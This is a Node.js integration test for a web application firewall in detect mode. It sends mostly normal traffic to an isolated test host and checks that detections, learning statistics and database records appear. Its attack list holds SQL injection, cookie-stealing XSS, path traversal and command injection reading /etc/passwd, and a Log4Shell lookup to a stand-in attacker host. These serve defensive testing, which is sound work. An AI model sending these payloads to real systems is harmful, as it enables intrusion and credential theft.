// Drives the isolated instance: protects one host in detect mode, sends traffic and waits for what the agent reports
const http = require("http");
const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));
const domain = "app.test";
const started = Date.now();
const minutes = () => ((Date.now() - started) / 60000).toFixed(1);
const log = (...args) => console.log(`[${minutes()}m]`, ...args);

let token = "";
async function api(method, path, body) {
	const res = await fetch(`http://npm:81/api${path}`, {
		method,
		headers: { "content-type": "application/json", ...(token ? { authorization: `Bearer ${token}` } : {}) },
		body: body ? JSON.stringify(body) : undefined,
		signal: AbortSignal.timeout(60000),
	});
	const text = await res.text();
	if (!res.ok) throw new Error(`${method} ${path}: ${res.status} ${text.slice(0, 300)}`);
	return JSON.parse(text);
}

async function until(name, limit, check) {
	const end = Date.now() + limit * 60000;
	let last = "";
	while (Date.now() < end) {
		try {
			const value = await check();
			if (value) return value;
		} catch (err) {
			last = err.message;
		}
		await sleep(5000);
	}
	throw new Error(`Timed out waiting for ${name}. ${last}`);
}

const sent = { normal: 0, malicious: 0, statuses: {} };
function request(path, source, method = "GET", body = "") {
	return new Promise((resolve) => {
		const req = http.request(
			{
				host: "npm",
				port: 80,
				path,
				method,
				timeout: 10000,
				headers: {
					host: domain,
					"x-forwarded-for": source,
					"user-agent": "Mozilla/5.0 (X11; Linux x86_64) live-test",
					...(body ? { "content-type": "application/x-www-form-urlencoded" } : {}),
				},
			},
			(res) => {
				res.resume();
				res.on("end", () => resolve(res.statusCode));
			},
		);
		req.on("timeout", () => req.destroy());
		req.on("error", () => resolve(0));
		req.end(body);
	});
}

const words = ["shoes", "lamp", "chair", "book", "phone", "desk", "bike", "coat"];
const attacks = [
	"/search?q=%27%20OR%201%3D1%20--",
	"/products?id=1%20UNION%20SELECT%20username%2Cpassword%20FROM%20users",
	"/search?q=%3Cscript%3Ealert(document.cookie)%3C%2Fscript%3E",
	"/download?file=..%2F..%2F..%2F..%2Fetc%2Fpasswd",
	"/ping?host=127.0.0.1%3Bcat%20%2Fetc%2Fpasswd",
	"/search?q=%24%7Bjndi%3Aldap%3A%2F%2Fattacker.invalid%2Fa%7D",
];
async function traffic(i) {
	const source = `198.51.100.${1 + (i % 200)}`;
	let status;
	if (i % 25 === 24) {
		status = await request(attacks[Math.floor(i / 25) % attacks.length], `203.0.113.${1 + (i % 20)}`);
		sent.malicious++;
	} else {
		const word = words[i % words.length];
		status =
			i % 7 === 0
				? await request("/login", source, "POST", `username=user${i % 50}&remember=on`)
				: await request([`/`, `/products?id=${i % 300}`, `/search?q=${word}`, `/about`][i % 4], source);
		sent.normal++;
	}
	sent.statuses[status] = (sent.statuses[status] ?? 0) + 1;
}

async function main() {
	await until("the API", 5, async () => {
		token = (await api("POST", "/tokens", { identity: "admin@example.com", secret: process.env.ADMIN })).token;
		return true;
	});
	const host = await api("POST", "/nginx/proxy-hosts", {
		domain_names: [domain],
		forward_scheme: "http",
		forward_host: process.env.BACKEND,
		forward_port: 3000,
	});
	const { settings } = await api("GET", `/security/hosts/${host.id}`);
	settings.waf = { ...settings.waf, enabled: true, mode: "detect" };
	await api("PUT", `/security/hosts/${host.id}`, settings);
	await until("the agent to enforce the host's policy", 12, async () => {
		const status = await api("GET", "/security/status");
		const row = status.hosts.find((item) => item.id === host.id);
		return status.appsec && row?.protected && row.mode === "detect" && row.deployment.active === 1;
	});
	await until("a proxied request", 3, async () => (await request("/", "198.51.100.1")) === 200);
	log("Agent enforces the policy in detect mode; sending traffic");

	const baseline = (await api("GET", "/security/statistics?window=24h")).totals.requests ?? 0;
	log("Inspected requests before the test traffic:", baseline);
	const samples = [baseline];
	let i = 0;
	let stop = false;
	const sender = (async () => {
		while (!stop) {
			await Promise.all([traffic(i++), traffic(i++)]);
			await sleep(250);
		}
	})();

	const found = {};
	let app;
	let stats;
	let reported = 0;
	// 25 minutes from the moment the agent was healthy
	const end = Date.now() + 25 * 60000;
	while (Date.now() < end) {
		await sleep(30000);
		try {
			stats = await api("GET", "/security/statistics?window=24h");
		} catch (err) {
			log(err.message);
			continue;
		}
		app = stats.apps.find((item) => item.domain === domain);
		const learnt = app?.learning?.statistics;
		const count = stats.totals.requests ?? 0;
		if (count !== samples.at(-1)) {
			samples.push(count);
			log("Inspected requests now", count, "after sending", sent.normal, "normal and", sent.malicious, "malicious");
		}
		// More than the attacks alone, so that normal requests are what raised it
		found.requests = count > baseline + sent.malicious;
		found.detections = Object.values(stats.totals.confidence ?? {}).some((count) => count > 0);
		found.level = Boolean(learnt?.learning_level);
		found.recommendation = Boolean(learnt?.recommendation);
		if (Date.now() > reported) {
			reported = Date.now() + 5 * 60000;
			log("sent", JSON.stringify(sent), "requests", stats.totals.requests, "confidence",
				JSON.stringify(stats.totals.confidence), "learning", JSON.stringify(learnt), "run",
				JSON.stringify(stats.learning_run));
		}
		if (Object.values(found).every(Boolean)) break;
	}
	stop = true;
	await sender;

	const events = await api("GET", "/security/events?limit=500");
	const detections = events.filter((event) => event.host === domain);
	log("Sent", JSON.stringify(sent));
	log("Checks", JSON.stringify(found));
	log("24h totals", JSON.stringify(stats?.totals));
	log("Application", JSON.stringify(app));
	log("Learning run", JSON.stringify(stats?.learning_run));
	log(`Events recorded for ${domain}: ${detections.length}`);
	for (const event of detections.slice(0, 5)) log(" ", JSON.stringify(event));
	for (const window of ["7d", "30d"]) {
		const other = await api("GET", `/security/statistics?window=${window}`);
		log(window, "requests", other.totals.requests);
	}
	log("Inspected request samples", JSON.stringify(samples));

	const { Client } = require("pg");
	const db = new Client({ host: "pg", user: "postgres", database: "npm" });
	await db.connect();
	const rows = async (text) => (await db.query(text, [domain])).rows;
	const stored = {
		traffic: await rows(
			"SELECT metric, sum(value)::int AS total FROM npm_ha.traffic WHERE asset = $1 GROUP BY 1 ORDER BY 1",
		),
		events: await rows(
			"SELECT action, sum(count)::int AS total FROM npm_ha.security_event WHERE host = $1 GROUP BY 1",
		),
		learning: await rows(
			`SELECT statistics->>'learning_level' AS level, statistics->>'recommendation' AS recommendation,
			computed_at FROM npm_ha.learning WHERE asset = $1`,
		),
	};
	await db.end();
	log("Stored in PostgreSQL", JSON.stringify(stored));
	found.persisted =
		stored.traffic.some((row) => row.metric === "requests" && row.total > 0) &&
		stored.events.length > 0 &&
		Boolean(stored.learning[0]?.level && stored.learning[0]?.recommendation);
	const ok = Object.values(found).length === 5 && Object.values(found).every(Boolean) && detections.length > 0;
	log(ok ? "PASSED" : "FAILED");
	process.exitCode = ok ? 0 : 1;
}

main().catch((err) => {
	log("FAILED", err.message);
	process.exit(1);
});
